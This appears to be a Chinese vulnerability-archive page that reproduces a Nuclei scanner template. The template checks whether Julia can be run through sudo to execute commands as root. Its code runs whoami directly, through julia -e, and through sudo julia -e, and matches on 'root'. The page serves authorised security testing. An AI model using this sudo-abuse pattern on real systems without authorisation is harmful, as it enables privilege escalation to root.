---
title: 'privesc-julia: Julia - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Julia
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-julia.yaml
biupoc_url: https://poc.biu.life/ti/bb_NSVAZ8oAhH3_cjAsKcTy52OOu1a3nFKWFSMZAAKZTYuJze24WY7rLfcWkcHyE0lJ35PYqWp6e6VwfBaGg
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://gtfobins.org/
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md
---

# privesc-julia: Julia - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bb_NSVAZ8oAhH3_cjAsKcTy52OOu1a3nFKWFSMZAAKZTYuJze24WY7rLfcWkcHyE0lJ35PYqWp6e6VwfBaGg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Julia
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Julia is a high-level, high-performance programming language for technical computing. It is designed for numerical and scientific computing, but it is also used for general-purpose programming. Julia is known for its speed and ease of use, and it has a growing community of users and developers.

## PoC

```yaml
id: privesc-julia

info:
  name: Julia - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    Julia is a high-level, high-performance programming language for technical computing. It is designed for numerical and scientific computing, but it is also used for general-purpose programming. Julia is known for its speed and ease of use, and it has a growing community of users and developers.
  reference:
    - https://gtfobins.github.io/gtfobins/julia/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,julia,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      julia -e 'run(`whoami`)'

  - engine:
      - sh
      - bash
    source: |
      sudo julia -e 'run(`whoami`)'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a004730450221008d85deaa2efefdc7c48987714890a6f5ad8b8c59b6c195d2185c4eebe7232cde02205b151f5ed1931a9de61ca47d19b2f3b448085db3773b4dafbb30413d570cbff9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-julia-julia-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-julia-julia-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-julia.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://gtfobins.org/
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md
